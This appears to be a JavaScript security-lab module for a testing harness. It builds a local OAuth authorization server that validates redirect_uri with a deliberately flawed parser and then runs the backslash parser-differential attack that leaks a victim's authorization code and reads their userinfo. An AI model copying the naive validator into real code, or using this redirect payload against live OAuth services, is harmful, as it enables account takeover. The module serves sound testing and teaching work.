// Reference lab: the authorization server validates redirect_uri with an RFC 3986-style
// authority parse (authority = up to the first "/", host = after the last "@"), while
// browsers parse with WHATWG rules, where "\" ends the authority in http(s) URLs.
// Vulnerable: http://ATTACKER\@localhost:<client>/callback passes as the client's host and
// the browser delivers the code to ATTACKER. Patched: exact match on the registered URI.
// Two servers: the authorization server and the (public, SPA-style) client.
import { randomUUID } from 'node:crypto';
import { client, json, serve } from './_kit.mjs';

export const meta = { playbook: 'oauth-redirect-uri-parser-differential' };

/** The vulnerable validator: authority up to the first "/", "?" or "#"; host after the last "@". */
function naiveOrigin(uri) {
  const m = /^(https?):\/\/([^/?#]*)(\/[^?#]*)?/i.exec(uri);
  if (!m) return undefined;
  const hostport = m[2].slice(m[2].lastIndexOf('@') + 1).toLowerCase();
  return { scheme: m[1].toLowerCase(), hostport, path: m[3] ?? '/' };
}

export async function start({ patched }) {
  const app = await serve((req, res, url) => {
    if (url.pathname === '/callback') return json(res, 200, { received: url.searchParams.has('code') });
    return json(res, 200, { app: 'Lumen notes', login: '/login' });
  });
  const registered = `${app.url.replace('127.0.0.1', 'localhost')}/callback`;
  const reg = naiveOrigin(registered);
  const codes = new Map();
  const tokens = new Map();
  const allowed = (uri) => {
    if (patched) return uri === registered;
    const o = naiveOrigin(uri);
    return !!o && o.scheme === reg.scheme && o.hostport === reg.hostport && o.path.startsWith('/callback');
  };
  const as = await serve((req, res, url, raw) => {
    const user = /(?:^|;\s*)as_session=(\w+)/.exec(req.headers.cookie ?? '')?.[1];
    if (url.pathname === '/.well-known/openid-configuration')
      return json(res, 200, { issuer: 'as', authorization_endpoint: '/authorize', token_endpoint: '/token', userinfo_endpoint: '/userinfo', code_challenge_methods_supported: ['S256'] });
    if (url.pathname === '/authorize') {
      const p = url.searchParams;
      if (p.get('client_id') !== 'lumen-web') return json(res, 400, { error: 'unauthorized_client' });
      const ru = p.get('redirect_uri') ?? '';
      if (!allowed(ru)) return json(res, 400, { error: 'invalid_request', error_description: 'redirect_uri not registered' });
      if (!user) return json(res, 401, { error: 'login_required' });
      const code = randomUUID();
      codes.set(code, { user, ru });
      res.writeHead(302, { location: `${ru}${ru.includes('?') ? '&' : '?'}code=${code}&state=${encodeURIComponent(p.get('state') ?? '')}` });
      return res.end();
    }
    if (url.pathname === '/token' && req.method === 'POST') {
      const p = new URLSearchParams(raw);
      const c = codes.get(p.get('code') ?? '');
      if (!c || p.get('client_id') !== 'lumen-web' || p.get('redirect_uri') !== c.ru) return json(res, 400, { error: 'invalid_grant' });
      codes.delete(p.get('code'));
      const t = randomUUID();
      tokens.set(t, c.user);
      return json(res, 200, { access_token: t, token_type: 'Bearer' });
    }
    if (url.pathname === '/userinfo') {
      const u = tokens.get(/^Bearer (.+)$/.exec(req.headers.authorization ?? '')?.[1]);
      return u ? json(res, 200, { sub: u, email: `${u}@lumen.example`, notes: u === 'victim' ? 'VICTIM-USERINFO-MARKER' : '' }) : json(res, 401, { error: 'invalid_token' });
    }
    return json(res, 404, { error: 'not found' });
  });
  return { url: as.url, appUrl: app.url, registered, close: async () => (await as.close(), await app.close()) };
}

export async function verify(base, lab) {
  const http = client(base);
  const victim = { cookie: 'as_session=victim' };
  const registered = lab.registered;
  const port = new URL(registered).port;
  const auth = (ru) => `/authorize?response_type=code&client_id=lumen-web&state=s1&redirect_uri=${encodeURIComponent(ru)}`;
  await http('GET', '/.well-known/openid-configuration');
  const legit = await http('GET', auth(registered), { headers: victim });
  const foreign = await http('GET', auth('http://127.0.0.1:9/callback'), { headers: victim });
  const userinfoTrick = await http('GET', auth(`http://localhost:${port}@127.0.0.1:9/callback`), { headers: victim });
  const evil = `http://127.0.0.1:9\\@localhost:${port}/callback`;
  const r = await http('GET', auth(evil), { headers: victim });
  // the victim's BROWSER resolves the Location with WHATWG rules
  const loc = r.headers.get('location') ? new URL(r.headers.get('location')) : undefined;
  const leakedTo = loc?.host;
  const code = loc?.searchParams.get('code');
  let marker = false;
  if (code && leakedTo === '127.0.0.1:9') {
    const tok = await http('POST', '/token', {
      headers: { 'content-type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ grant_type: 'authorization_code', code, client_id: 'lumen-web', redirect_uri: evil }).toString(),
    });
    const ui = await http('GET', '/userinfo', { token: tok.json?.access_token });
    marker = ui.text.includes('VICTIM-USERINFO-MARKER');
  }
  return {
    control: legit.status === 302 && foreign.status === 400 && userinfoTrick.status === 400,
    controlEvidence: `registered ${legit.status}, foreign host ${foreign.status}, userinfo@ form ${userinfoTrick.status}`,
    ok: leakedTo === '127.0.0.1:9' && marker,
    evidence: `backslash form → ${r.status}; browser sends the code to ${leakedTo ?? 'nowhere'}; victim's userinfo ${marker ? 'read' : 'not read'}`,
    steps: ['map-oauth-flow', 'baseline-validation', 'parser-variants', 'redeem-or-inject'],
  };
}
